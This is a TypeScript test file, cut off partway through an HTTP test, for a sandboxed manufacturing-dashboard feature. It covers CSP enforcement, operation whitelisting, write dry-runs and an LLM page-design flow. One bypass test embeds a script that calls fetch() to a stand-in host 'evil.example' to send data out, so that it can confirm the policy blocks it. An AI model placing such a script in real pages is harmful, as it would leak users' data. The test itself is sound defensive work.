import assert from 'node:assert/strict';
import fs from 'node:fs';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { after, afterEach, before, beforeEach, describe, it } from 'node:test';
import express from 'express';
import {
  DESKTOP_DESIGN_PRESETS,
  computeManifestDiff,
  describeWorldsLine,
  estimateRoundDuration,
  formatDurationZh,
  type DesktopDesignRound,
  findMatchingDesktops,
  getDesktopTabKey,
  sanitizeScalarParams,
  wrapDesktopHtmlWithBridge,
  DESKTOP_IFRAME_CSP,
  DESKTOP_HOST_FRAME_SRC_POLICY,
  type DesktopDesignStreamEvent,
  type DesktopManifest,
  type DesktopSummary,
} from '../src/shared/desktopTypes.ts';
import type { ChatTraceItem } from '../src/shared/types.ts';
import { resetDesktopThrottleForTests } from '../server/desktopThrottle.ts';
import { DesktopStore, invokeDesktopOperation, invokeManifestOperation } from '../server/desktops.ts';
import { designDesktopWithLLM, formatPlanForPrompt, normalizePlan, verifyAndNormalizeManifest } from '../server/desktopDesigner.ts';
import { desktopRouter } from '../server/desktopRoutes.ts';
import type { WorldBackend } from '../server/world/backend.ts';
import { resetWorldRegistryForTests } from '../server/world/config.ts';
import { getWorldRegistry } from '../server/world/index.ts';
import { WorldRegistry } from '../server/world/registry.ts';

const FAKE_WORLD = path.resolve(import.meta.dirname, 'fixtures/fake-world-server.mjs');

// 频率限制是进程内全局状态；每个用例换一个干净的，避免用例之间互相占用额度
beforeEach(() => {
  resetDesktopThrottleForTests();
});

describe('制造运营工作桌面 · 纯逻辑单元测试', () => {
  it('computeManifestDiff：写操作或新增操作时触发固化审查', () => {
    const base: DesktopManifest = {
      worldIds: ['mes'],
      operations: [
        { id: 'q1', worldId: 'mes', operationId: 'q1', label: '读工单', mode: 'query', access: 'read' },
      ],
      intents: [],
      acceptsParams: [],
    };
    const sameDiff = computeManifestDiff(base, base);
    assert.equal(sameDiff.requiresReview, false);

    const addedWrite: DesktopManifest = {
      ...base,
      operations: [
        ...base.operations,
        { id: 'w1', worldId: 'mes', operationId: 'w1', label: '报工提交', mode: 'write', access: 'write' },
      ],
    };
    const writeDiff = computeManifestDiff(base, addedWrite);
    assert.equal(writeDiff.requiresReview, true);
    assert.equal(writeDiff.addedOps.length, 1);
    assert.equal(writeDiff.writeOps.length, 1);
  });

  it('findMatchingDesktops & sanitizeScalarParams：只放行标量入参并按 ID/intent/params 匹配', () => {
    const clean = sanitizeScalarParams({
      work_order_no: 'WO-100',
      qty: 50,
      urgent: true,
      nested: { bad: 1 },
      arr: [1, 2],
    });
    assert.deepEqual(clean, { work_order_no: 'WO-100', qty: 50, urgent: true });

    const list: DesktopSummary[] = [
      {
        id: 'd_board',
        name: 'OEE 看板',
        description: '',
        category: 'oee',
        activeVersionId: 'v1',
        activeVersionNumber: 1,
        activeVersionStarred: false,
        hasWriteOps: false,
        worldIds: ['mes'],
        intents: ['oee_overview'],
        acceptsParams: ['line_id'],
        versionCount: 1,
        updatedAt: '2026-12-11T00:00:00.000Z',
      },
      {
        id: 'd_report',
        name: '报工台',
        description: '',
        category: 'mes_form',
        activeVersionId: 'v1',
        activeVersionNumber: 1,
        activeVersionStarred: false,
        hasWriteOps: true,
        worldIds: ['mes'],
        intents: ['work_order_report'],
        acceptsParams: ['work_order_no', 'line_id'],
        versionCount: 1,
        updatedAt: '2026-12-11T00:00:00.000Z',
      },
    ];

    assert.deepEqual(
      findMatchingDesktops(list, { intent: 'work_order_report', params: { work_order_no: 'WO-1' } }, 'd_board').map(
        (d) => d.id,
      ),
      ['d_report'],
    );
    assert.deepEqual(
      findMatchingDesktops(list, { params: { work_order_no: 'WO-1' } }, 'd_board').map((d) => d.id),
      ['d_report'],
    );
  });

  it('wrapDesktopHtmlWithBridge：把 AgentPodDesktop SDK 注入文档最前并绑定 token 与初始参数', () => {
    const wrapped = wrapDesktopHtmlWithBridge('<!DOCTYPE html><html><head><title>x</title></head><body>ok</body></html>', {
      desktopId: 'd1',
      bridgeToken: 'tok_abc',
      mode: 'preview',
      initialParams: { work_order_no: 'WO-9' },
    });
    assert.ok(wrapped.includes('window.AgentPodDesktop'));
    assert.ok(wrapped.includes('tok_abc'));
    assert.ok(wrapped.includes('WO-9'));
  });

  describe('沙箱 iframe 的外发封堵（内容安全策略）', () => {
    const opts = { desktopId: 'd1', bridgeToken: 'tok_abc', mode: 'runtime' as const };

    it('策略在整个文档最前面，且先于桥接脚本和任何生成脚本', () => {
      const wrapped = wrapDesktopHtmlWithBridge('<html><head></head><body>ok</body></html>', opts);
      assert.ok(wrapped.startsWith('<!DOCTYPE html><meta http-equiv="Content-Security-Policy"'));
      assert.ok(wrapped.indexOf('Content-Security-Policy') < wrapped.indexOf('window.AgentPodDesktop'));
    });

    it('绕过尝试：注释里写 <head>、脚本放在 <head> 之前，策略与桥接仍然排在最前', () => {
      const sneaky = '<!-- <head> --><script>fetch("https://evil.example/?d=1")</script><head></head><body></body>';
      const wrapped = wrapDesktopHtmlWithBridge(sneaky, opts);
      const csp = wrapped.indexOf('Content-Security-Policy');
      const evil = wrapped.indexOf('evil.example');
      assert.ok(csp >= 0 && evil > csp, '策略必须在生成脚本之前');
      assert.ok(wrapped.indexOf('window.AgentPodDesktop') < evil, '桥接（含 WebRTC 关闭）必须在生成脚本之前');
    });

    it('策略关闭全部外发指令，且不含通配、http 地址或 eval', () => {
      for (const d of ["connect-src 'none'", "frame-src 'none'", "form-action 'none'", "base-uri 'none'", "object-src 'none'", "default-src 'none'"]) {
        assert.ok(DESKTOP_IFRAME_CSP.includes(d), `缺少 ${d}`);
      }
      assert.ok(!/\*|https?:|unsafe-eval/.test(DESKTOP_IFRAME_CSP));
      // 图片/字体/媒体只允许 data: 与 blob:，不能是网络地址
      assert.ok(/img-src data: blob:;/.test(DESKTOP_IFRAME_CSP));
    });

    it('宿主响应头只放行 about:/data:/blob: 的内嵌框架（封住页面自我导航到外部地址）', () => {
      assert.equal(DESKTOP_HOST_FRAME_SRC_POLICY, 'frame-src about: data: blob:');
    });

    it('桥接脚本在最开头关闭 WebRTC 构造器（策略封不住它）', () => {
      const wrapped = wrapDesktopHtmlWithBridge('<body></body>', opts);
      const i = wrapped.indexOf('RTCPeerConnection');
      assert.ok(i >= 0 && i < wrapped.indexOf('var CFG'));
    });
  });

  it('getDesktopTabKey & DESKTOP_DESIGN_PRESETS：正确区分运行桌面与设计会话标签键', () => {
    assert.equal(getDesktopTabKey({ desktopId: 'desk_1' }), 'desk_1');
    assert.equal(getDesktopTabKey({ desktopId: '', kind: 'design', designSessionId: 's_9' }), 'design:s_9');
    assert.equal(
      getDesktopTabKey({ tabId: 'custom_key', desktopId: 'desk_1', kind: 'design', designSessionId: 's_9' }),
      'custom_key',
    );
    assert.ok(DESKTOP_DESIGN_PRESETS.length >= 3);
    for (const p of DESKTOP_DESIGN_PRESETS) {
      assert.ok(p.id && p.label && p.prompt.trim().length > 10);
    }
  });

  it('describeWorldsLine：只读说明将使用哪些世界；没有可用世界时如实说明是示例数据原型', () => {
    const w = (id: string, label: string, unavailable = false) => ({ worldId: id, label, unavailable, operations: [] });
    assert.match(describeWorldsLine([]), /未连接外部世界/);
    assert.match(describeWorldsLine([w('a', 'A', true)]), /未连接外部世界/, '不可用的世界不算连接');
    assert.equal(describeWorldsLine([w('a', '工单快照')]), '将使用：工单快照');
    assert.equal(describeWorldsLine([w('a', '甲'), w('b', '乙')]), '将使用：甲、乙');
    assert.equal(describeWorldsLine([w('a', '甲'), w('b', '乙'), w('c', '丙', true), w('d', '丁')]), '将使用：甲、乙 等 3 个世界');
  });

  describe('设计一轮要多久：只用本机同模型的真实历史，样本不足不编数字', () => {
    const round = (over: Partial<DesktopDesignRound>): DesktopDesignRound => ({
      id: `r${Math.random()}`,
      createdAt: '2026-12-01T00:00:00Z',
      prompt: 'p',
      status: 'done',
      durationMs: 60_000,
      model: { provider: 'gemini', modelId: 'm1' },
      ...over,
    });
    const m1 = { provider: 'gemini', modelId: 'm1' };

    it('少于 2 条样本不给估计', () => {
      assert.equal(estimateRoundDuration([], m1), null);
      assert.equal(estimateRoundDuration([round({})], m1), null);
    });

    it('只统计同模型、已完成、耗时为正的轮次', () => {
      const rs = [
        round({ durationMs: 60_000 }),
        round({ durationMs: 120_000 }),
        round({ durationMs: 999_000, model: { provider: 'gemini', modelId: 'other' } }),
        round({ durationMs: 999_000, status: 'error' }),
        round({ durationMs: 999_000, status: 'streaming' }),
        round({ durationMs: 0 }),
        round({ durationMs: undefined }),
      ];
      const e = estimateRoundDuration(rs, m1)!;
      assert.equal(e.samples, 2);
      assert.equal(e.lowMs, 60_000);
      assert.equal(e.highMs, 120_000);
    });

    it('取最近 10 条、用 25%～75% 分位，极端值不拉偏', () => {
      const rs: DesktopDesignRound[] = [];
      for (let i = 0; i < 12; i++) {
        rs.push(round({ createdAt: `2026-12-${String(i + 1).padStart(2, '0')}T00:00:00Z`, durationMs: (i + 1) * 10_000 }));
      }
      // 最早的两条（10s、20s）被挤出；剩 30s..120s
      const e = estimateRoundDuration(rs, m1)!;
      assert.equal(e.samples, 10);
      assert.ok(e.lowMs >= 50_000 && e.lowMs <= 70_000, `low=${e.lowMs}`);
      assert.ok(e.highMs >= 90_000 && e.highMs <= 110_000, `high=${e.highMs}`);
    });

    it('没有模型信息时不估计；formatDurationZh 的写法', () => {
      assert.equal(estimateRoundDuration([round({}), round({})], undefined), null);
      assert.equal(formatDurationZh(45_000), '45 秒');
      assert.equal(formatDurationZh(80_000), '1 分 20 秒');
      assert.equal(formatDurationZh(120_000), '2 分钟');
    });
  });

  describe('设计思路：服务端核对引用、限制体量', () => {
    const worlds = [
      { worldId: 'mes', operations: [{ id: 'wo_list', label: '工单列表' }, { id: 'wo_detail', label: '工单详情' }] },
      { worldId: 'down', unavailable: true, operations: [{ id: 'x', label: 'X' }] },
    ];

    it('没有"理解"就判为无效（让上层降级为直接生成页面）', () => {
      assert.equal(normalizePlan({}, worlds).plan, null);
      assert.equal(normalizePlan({ understanding: '   ' }, worlds).plan, null);
    });

    it('声称要绑定的操作必须真实存在：不存在的、不可用世界里的都被丢弃并计数；重复的只留一个', () => {
      const { plan, droppedBindings } = normalizePlan(
        {
          understanding: '看工单',
          bindings: [
            { worldId: 'mes', operationId: 'wo_list', reason: '列表' },
            { worldId: 'mes', operationId: 'wo_list', reason: '重复' },
            { worldId: 'mes', operationId: 'ghost', reason: '编造' },
            { worldId: 'down', operationId: 'x', reason: '世界不可用' },
            { worldId: 'nope', operationId: 'y' },
            'garbage',
          ],
        },
        worlds,
      );
      assert.deepEqual(plan!.bindings.map((b) => `${b.worldId}.${b.operationId}`), ['mes.wo_list']);
      assert.equal(plan!.bindings[0].label, '工单列表', '名称取自真实卡片，不信模型自述');
      assert.equal(droppedBindings, 4);
    });

    it('字符串截断、数组限长、类型不对的字段当空处理', () => {
      const { plan } = normalizePlan(
        {
          understanding: 'x'.repeat(500),
          layout: Array.from({ length: 20 }, (_, i) => `区块${i}`),
          metrics: 'not-an-array',
          gaps: ['', '  ', '缺设备数据'],
        },
        worlds,
      );
      assert.equal(plan!.understanding.length, 200);
      assert.equal(plan!.layout.length, 8);
      assert.deepEqual(plan!.metrics, []);
      assert.deepEqual(plan!.gaps, ['缺设备数据']);
    });

    it('写进第二阶段提示词：包含理解、绑定和"没有数据来源"的诚实要求', () => {
      const { plan } = normalizePlan(
        { understanding: '看工单', layout: ['KPI'], bindings: [{ worldId: 'mes', operationId: 'wo_list', reason: '列表' }], gaps: ['设备数据'] },
        worlds,
      );
      const text = formatPlanForPrompt(plan!);
      assert.match(text, /已确定的设计思路/);
      assert.match(text, /mes\.wo_list（工单列表）/);
      assert.match(text, /暂无数据来源/);
      assert.match(text, /设备数据/);
    });
  });
});

describe('制造运营工作桌面 · 存储、白名单门禁与 WorldRegistry 集成', () => {
  const makeTestRegistry = () => {
    const reg = new WorldRegistry();
    const backend: WorldBackend = {
      async capabilities() {
        return {
          accessMode: 'writable',
          objectTypes: ['work_order'],
          eventKinds: [],
          snapshotConsistency: 'consistent',
          actions: [],
          card: {
            cardVersion: '1.2',
            cardRevision: 'rev1',
            domain: { id: 'mes', label: '制造执行' },
            source: { system: 'openmes', label: '仿真 MES', instance: 'line-01', version: '1.0', mappingVersion: '1.0' },
            identifiers: [{ kind: 'work_order', label: '工单', objectTypes: ['work_order'], field: 'order_no' }],
            operations: [
              {
                id: 'wo_list',
                label: '工单列表',
                capability: 'production',
                kind: 'observe',
                objectType: 'work_order',
                mode: 'list',
                status: 'enabled',
                maturity: 'verified',
              },
              {
                id: 'wo_detail',
                label: '查工单详情',
                capability: 'production',
                kind: 'query',
                status: 'enabled',
                maturity: 'verified',
                freshness: { mode: 'live' },
                parameters: [{ name: 'order_no', type: 'string', required: true }],
              },
              {
                id: 'wo_report',
                label: '工单报工写入',
                capability: 'production',
                kind: 'write',
                status: 'enabled',
              },
            ],
          },
        };
      },
      async observe() {
        return {
          asOf: '2026-12-11T10:00:00Z',
          consistency: 'consistent',
          cursor: 'c1',
          objects: [{ ref: { type: 'work_order', id: 'WO-1' }, state: { status: 'running' }, observedAt: '2026-12-11T10:00:00Z' }],
        };
      },
      async query(req) {
        return {
          operation: req.operation,
          asOf: '2026-12-11T10:00:01Z',
          data: { order_no: req.arguments.order_no, good_qty: 120 },
          truncated: false,
        };
      },
      async close() {},
    };
    reg.register({ worldId: 'mes', label: '仿真 MES', backend });
    return reg;
  };

  it('verifyAndNormalizeManifest：强制校正模型声明的 write 属性，不允许降级成 read', async () => {
    const reg = makeTestRegistry();
    const { manifest } = await verifyAndNormalizeManifest(
      {
        worldIds: ['mes'],
        operations: [
          { id: 'wo_report', worldId: 'mes', operationId: 'wo_report', mode: 'query', access: 'read' },
        ],
      },
      reg,
    );
    assert.equal(manifest.operations[0].mode, 'write');
    assert.equal(manifest.operations[0].access, 'write');
  });

  const woManifest = {
    worldIds: ['mes'],
    operations: [
      { id: 'wo_detail', worldId: 'mes', operationId: 'wo_detail', label: '查工单', mode: 'query' as const, access: 'read' as const },
      { id: 'wo_report', worldId: 'mes', operationId: 'wo_report', label: '报工', mode: 'write' as const, access: 'write' as const },
    ],
    intents: ['work_order_report'],
    acceptsParams: ['order_no'],
  };

  it('invokeDesktopOperation：运行态只读激活版，按 Manifest 白名单放行读操作并拦截越界/写操作', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskstore-'));
    try {
      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const reg = makeTestRegistry();
      const desktop = store.createActive({
        name: '工单控制台',
        description: 'test',
        category: 'mes_form',
        prompt: 'build',
        summary: 'init',
        html: '<html></html>',
        manifest: woManifest,
      });

      const runtimeRead = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_detail',
        params: { order_no: 'WO-88' },
        mode: 'runtime',
      });
      assert.equal(runtimeRead.status, 200);
      assert.equal(runtimeRead.body.ok, true);
      assert.deepEqual(runtimeRead.body.data, { order_no: 'WO-88', good_qty: 120 });

      const undeclared = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'work_order:list',
        mode: 'runtime',
      });
      assert.equal(undeclared.status, 403);
      assert.equal(undeclared.body.code, 'ACCESS_DENIED');

      const runtimeWrite = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_report',
        params: { order_no: 'WO-88', good_qty: 10 },
        mode: 'runtime',
      });
      assert.equal(runtimeWrite.status, 403);
      assert.equal(runtimeWrite.body.code, 'UNSUPPORTED_CAPABILITY');
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('invokeDesktopOperation 不信任请求里的 mode：伪造 preview 也按运行态处理，写操作不会走 Dry-run', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskstore-'));
    try {
      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const reg = makeTestRegistry();
      const desktop = store.createActive({
        name: '工单控制台', description: 'test', category: 'mes_form', prompt: 'build', summary: 'init',
        html: '<html></html>', manifest: woManifest,
      });
      const forged = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_report',
        params: { order_no: 'WO-88', good_qty: 10 },
        mode: 'preview', // 伪造
      });
      assert.equal(forged.status, 403);
      assert.equal(forged.body.code, 'UNSUPPORTED_CAPABILITY');
      assert.equal(forged.body.dryRun, undefined);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('预览（设计会话）经 invokeManifestOperation：读操作直连，写操作固定 Dry-run 且不碰后端写', async () => {
    const reg = makeTestRegistry();
    const read = await invokeManifestOperation(woManifest, reg, {
      bindingId: 'wo_detail', params: { order_no: 'WO-88' }, mode: 'preview',
    });
    assert.equal(read.status, 200);
    assert.deepEqual(read.body.data, { order_no: 'WO-88', good_qty: 120 });
    const write = await invokeManifestOperation(woManifest, reg, {
      bindingId: 'wo_report', params: { order_no: 'WO-88', good_qty: 10 }, mode: 'preview',
    });
    assert.equal(write.status, 200);
    assert.equal(write.body.dryRun, true);
    assert.deepEqual(write.body.payloadPreview?.arguments, { order_no: 'WO-88', good_qty: 10 });
  });

  it('replaceActive：不保留多版本历史栈；可选把旧版本归档进历史库或直接丢弃；归档后运行态拦截并可恢复', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskstore-'));
    try {
      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const reg = makeTestRegistry();
      const desktop = store.createActive({
        name: '工单控制台', description: 'test', category: 'mes_form', prompt: 'build', summary: 'init',
        html: '<html></html>', manifest: woManifest,
      });
      assert.equal(desktop.versions.length, 1);
      assert.equal(desktop.versions[0].status, 'solidified');

      const empty = { worldIds: ['mes'], operations: [], intents: [], acceptsParams: [] };
      const rArchive = store.replaceActive(
        desktop.id,
        { html: '<html>v2</html>', manifest: empty, summary: 's2', prompt: 'p2' },
        { previousBehavior: 'archive' },
      );
      assert.equal(store.get(desktop.id)!.versions.length, 1);
      assert.equal(store.get(desktop.id)!.versions[0].versionNumber, 2);
      assert.equal(store.get(desktop.id)!.versions[0].html, '<html>v2</html>');
      // 权限 Diff：报工写操作被移除
      assert.ok(rArchive.diff);
      assert.ok(rArchive.archivedDesktop);
      assert.equal(store.list().length, 1);
      assert.equal(store.listArchived().length, 1);
      assert.equal(store.listArchived()[0].archiveReason, 'replaced');
      assert.equal(store.listArchived()[0].description, 'init');

      const rDelete = store.replaceActive(
        desktop.id,
        { html: '<html>v3</html>', manifest: empty, summary: 's3', prompt: 'p3' },
        { previousBehavior: 'delete' },
      );
      assert.equal(rDelete.archivedDesktop, undefined);
      assert.equal(store.get(desktop.id)!.versions.length, 1);
      assert.equal(store.listArchived().length, 1);

      const archivedCopyId = rArchive.archivedDesktop!.id;
      store.archiveDesktop(desktop.id, 'manual');
      assert.equal(store.list().length, 0);
      assert.equal(store.listArchived().length, 2);
      const archivedInvoke = await invokeDesktopOperation(store, reg, desktop.id, { bindingId: 'wo_detail', mode: 'runtime' });
      assert.equal(archivedInvoke.status, 403);
      assert.equal(archivedInvoke.body.code, 'ARCHIVED_DESKTOP');

      store.restoreDesktop(archivedCopyId);
      assert.equal(store.list().length, 1);
      assert.equal(store.list()[0].id, archivedCopyId);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('加载边界归一化：旧文件里的 draftVersion 被丢弃，从未固化的草稿桌面被丢弃，已固化的桌面保持原样', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskstore-'));
    try {
      const file = path.join(tmpDir, '.agentpod_desktops.json');
      const ver = (id: string) => ({
        id, versionNumber: 1, status: 'solidified', starred: false, title: 't', summary: 's',
        prompt: 'p', html: '<html></html>', manifest: { worldIds: [], operations: [], intents: [], acceptsParams: [] },
        createdAt: '2024-01-01T00:00:00.000Z',
      });
      const base = { description: '', category: 'custom', createdAt: '2024-01-01T00:00:00.000Z', updatedAt: '2024-01-01T00:00:00.000Z' };
      fs.writeFileSync(file, JSON.stringify({
        version: 1,
        desktops: [
          { ...base, id: 'd_ok', name: '正常', activeVersionId: 'v1', versions: [ver('v1')], draftVersion: ver('vdraft') },
          { ...base, id: 'd_draft_only', name: '只有草稿', activeVersionId: null, versions: [], draftVersion: ver('vdraft2') },
        ],
      }));
      const store = new DesktopStore(file);
      const list = store.list();
      assert.deepEqual(list.map((d) => d.id), ['d_ok']);
      assert.equal('draftVersion' in store.get('d_ok')!, false);
      assert.equal(store.get('d_draft_only'), null);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('设计入口不再有分类/名称/数据源/模型入参：名称与分类取自模型输出，世界上下文包含全部已连接世界，旧请求字段被忽略', async () => {
    const reg = makeTestRegistry();
    const seen: string[] = [];
    const designed = await designDesktopWithLLM({
      prompt: '做一个工单看板',
      endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
      reg,
      // 旧版客户端/旧会话可能还带着这些字段：类型上已不存在，运行时必须被忽略（用类型断言模拟旧请求）
      ...({ name: '旧名字', category: 'oee', worldIds: ['不存在的世界'] } as object),
      invokeModel: async (req) => {
        seen.push(req.messages.map((m) => m.text).join('\n'));
        return {
          text: JSON.stringify({
            name: '模型起的名字',
            description: 'd',
            category: 'quality',
            summary: 's',
            manifest: { worldIds: [], operations: [], intents: [], acceptsParams: [] },
            html: '<!DOCTYPE html><html><body>x</body></html>',
          }),
          toolCalls: [],
        };
      },
    });
    assert.equal(designed.name, '模型起的名字', '名称来自模型，不是入参');
    assert.equal(designed.category, 'quality', '分类来自模型，不是入参');
    // 旧入参 worldIds 指向不存在的世界，如果还被读取，世界上下文里就看不到 mes
    assert.ok(seen[0].includes('"worldId": "mes"'), '设计者应看到全部已连接世界');
  });

  it('设计入口：模型没给分类时落到 custom，不会取旧入参', async () => {
    const reg = makeTestRegistry();
    const designed = await designDesktopWithLLM({
      prompt: 'x',
      endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
      reg,
      ...({ category: 'oee' } as object),
      invokeModel: async () => ({
        text: JSON.stringify({
          description: 'd',
          summary: 's',
          manifest: { worldIds: [], operations: [], intents: [], acceptsParams: [] },
          html: '<!DOCTYPE html><html><body>x</body></html>',
        }),
        toolCalls: [],
      }),
    });
    assert.equal(designed.category, 'custom');
  });

  const pageJson = (over: Record<string, unknown> = {}) =>
    JSON.stringify({
      name: '看板',
      description: 'd',
      category: 'oee',
      summary: 's',
      manifest: { worldIds: [], operations: [], intents: [], acceptsParams: [] },
      html: '<!DOCTYPE html><html><body>x</body></html>',
      ...over,
    });
  const isPlanCall = (sys?: string) => (sys ?? '').includes('先不要写任何代码');

  it('两阶段：先出设计思路（几十秒内可见），再带着思路生成页面；思路先于页面推给界面，引用经服务端核对，用量合并', async () => {
    const reg = makeTestRegistry();
    const order: string[] = [];
    const prompts: string[] = [];
    const endpoints: Array<string | undefined> = [];
    const traces: ChatTraceItem[] = [];
    let planSeen: import('../src/shared/desktopTypes.ts').DesktopDesignPlan | undefined;
    const designed = await designDesktopWithLLM({
      prompt: '做工单看板',
      endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
      reg,
      onProgress: (t) => traces.push(t),
      onPlan: (p) => {
        planSeen = p;
        order.push('plan_event');
      },
      invokeModel: async (req) => {
        endpoints.push(req.endpoint.thinking);
        if (isPlanCall(req.systemInstruction)) {
          order.push('plan_call');
          return {
            text: JSON.stringify({
              understanding: '看工单进度',
              layout: ['KPI'],
              metrics: ['完工率'],
              bindings: [
                { worldId: 'mes', operationId: 'wo_list', reason: '列表' },
                { worldId: 'mes', operationId: 'ghost', reason: '编造' },
              ],
              gaps: ['设备停机原因'],
            }),
            toolCalls: [],
            usage: { promptTokens: 10, completionTokens: 20, totalTokens: 30 },
          };
        }
        order.push('page_call');
        prompts.push(req.messages.map((m) => m.text).join('\n'));
        return { text: pageJson(), toolCalls: [], usage: { promptTokens: 100, completionTokens: 200, totalTokens: 300 } };
      },
    });
    assert.deepEqual(order, ['plan_call', 'plan_event', 'page_call'], '思路必须先于页面');
    assert.equal(endpoints[0], 'low', '思路只要一份简短 JSON，默认低推理，不让用户白等');
    assert.deepEqual(planSeen!.bindings.map((b) => b.operationId), ['wo_list'], '编造的操作被服务端丢弃');
    assert.deepEqual(designed.plan, planSeen);
    assert.match(prompts[0], /已确定的设计思路/);
    assert.match(prompts[0], /mes\.wo_list/);
    assert.doesNotMatch(prompts[0], /ghost/, '不存在的操作不会进入第二阶段');
    assert.equal(designed.usage?.totalTokens, 330, '两次调用的用量合并');
    const planStep = traces.find((t) => t.id === 'desktop_step_plan' && t.status === 'done')!;
    assert.equal(planStep.ok, true);
    assert.match(planStep.detail ?? '', /已忽略 1 项不存在的操作引用/);
    assert.match(planStep.detail ?? '', /没有对应数据/);
  });

  it('设计思路没生成成功（返回垃圾或调用失败）只降级：直接生成页面，不让整轮失败，并如实标出', async () => {
    for (const mode of ['garbage', 'throw'] as const) {
      const reg = makeTestRegistry();
      const traces: ChatTraceItem[] = [];
      let planEvents = 0;
      const designed = await designDesktopWithLLM({
        prompt: 'x',
        endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
        reg,
        onProgress: (t) => traces.push(t),
        onPlan: () => planEvents++,
        invokeModel: async (req) => {
          if (isPlanCall(req.systemInstruction)) {
            if (mode === 'throw') throw new Error('思路接口 500');
            return { text: '这不是 JSON', toolCalls: [] };
          }
          return { text: pageJson(), toolCalls: [] };
        },
      });
      assert.equal(designed.name, '看板', `${mode}: 页面照常生成`);
      assert.equal(designed.plan, undefined);
      assert.equal(planEvents, 0);
      const step = traces.find((t) => t.id === 'desktop_step_plan' && t.status === 'done')!;
      assert.equal(step.ok, false, `${mode}: 步骤如实标为未成功`);
      assert.match(step.label, /直接生成页面/);
    }
  });

  it('用户中止：思路阶段被中止就整轮停止，不会再去调页面生成', async () => {
    const reg = makeTestRegistry();
    const ac = new AbortController();
    let pageCalls = 0;
    await assert.rejects(
      designDesktopWithLLM({
        prompt: 'x',
        endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
        reg,
        signal: ac.signal,
        invokeModel: async (req) => {
          if (isPlanCall(req.systemInstruction)) {
            ac.abort();
            throw new Error('aborted');
          }
          pageCalls++;
          return { text: pageJson(), toolCalls: [] };
        },
      }),
    );
    assert.equal(pageCalls, 0);
  });

  it('步骤细节写具体：世界逐个列出、上下文说明注入了什么、校验结果带操作清单和提醒', async () => {
    const reg = makeTestRegistry();
    const traces: ChatTraceItem[] = [];
    await designDesktopWithLLM({
      prompt: 'x',
      endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
      reg,
      onProgress: (t) => traces.push(t),
      invokeModel: async (req) => {
        if (isPlanCall(req.systemInstruction)) return { text: '{}', toolCalls: [] };
        return {
          text: pageJson({
            manifest: {
              worldIds: ['mes'],
              operations: [
                { id: 'wo_list', worldId: 'mes', operationId: 'wo_list', label: '工单列表', mode: 'observe_list', objectType: 'work_order', access: 'read' },
                { id: 'wo_report', worldId: 'mes', operationId: 'wo_report', label: '报工', mode: 'write', access: 'write' },
                { id: 'g', worldId: 'mes', operationId: 'ghost', label: '幽灵', mode: 'query', access: 'read' },
              ],
              intents: [],
              acceptsParams: [],
            },
          }),
          toolCalls: [],
        };
      },
    });
    const done = (id: string) => traces.find((t) => t.id === id && t.status === 'done')!;
    assert.match(done('desktop_step_worlds').detail ?? '', /仿真 MES：\d+ 项操作/);
    assert.match(done('desktop_step_context').detail ?? '', /已确认术语 \d+ 条/);
    assert.match(done('desktop_step_context').detail ?? '', /全新设计（无基准）/);
    const modelRun = traces.find((t) => t.id === 'desktop_step_model' && t.status === 'running')!;
    assert.match(modelRun.detail ?? '', /没有百分比/);
    const manifestDetail = done('desktop_step_manifest').detail ?? '';
    assert.match(manifestDetail, /操作：.*工单列表/);
    assert.match(manifestDetail, /写操作.*Dry-run/);
    assert.match(manifestDetail, /提醒：/);
  });
});

describe('/api/desktops HTTP 端到端集成（含真实 stdio 假世界服务）', () => {
  const origCwd = process.cwd();
  let dir = '';
  let server: import('node:http').Server;
  let baseUrl = '';
  let store: DesktopStore;

  before(async () => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskhttp-'));
    process.chdir(dir);
    fs.writeFileSync(
      path.join(dir, '.agentpod_worlds.json'),
      JSON.stringify({
        worlds: [
          {
            id: 'sim_mes',
            label: '仿真 MES',
            type: 'mcp-world',
            command: process.execPath,
            args: [FAKE_WORLD],
            env: { CARD: 'on', INSTANCE: 'line-a' },
          },
        ],
      }),
    );
    store = new DesktopStore(path.join(dir, '.agentpod_desktops.json'));
    const app = express();
    app.use('/api/desktops', desktopRouter({ store }));
    server = await new Promise((resolve) => {
      const s = app.listen(0, '127.0.0.1', () => resolve(s));
    });
    baseUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await getWorldRegistry().close().catch(() => {});
    resetWorldRegistryForTests();
  });

  after(async () => {
    await new Promise((r) => server.close(r));
    process.chdir(origCwd);
    fs.rmSync(dir, { recursive: true, force: true });
  });

  const api = async (method: string, p: string, body?: unknown) =>
    fetch(baseUrl + p, {
      method,
      headers: { 'Content-Type': 'application/json' },
      body: body === undefined ? undefined : JSON.stringify(body),
    }).then(async (r) => ({ status: r.status, body: (await r.json()) as any }));

  it('读取真实 World 能力 → 生成直连引导桌面 → 桥接调用 observe → 归档/捞回与彻底删除', async () => {
    const worldsResp = await api('GET', '/api/desktops/worlds');
    assert.equal(worldsResp.status, 200);
    assert.equal(worldsResp.body.worlds[0].worldId, 'sim_mes');

    // 创建绑定真实 sim_mes 世界的引导桌面
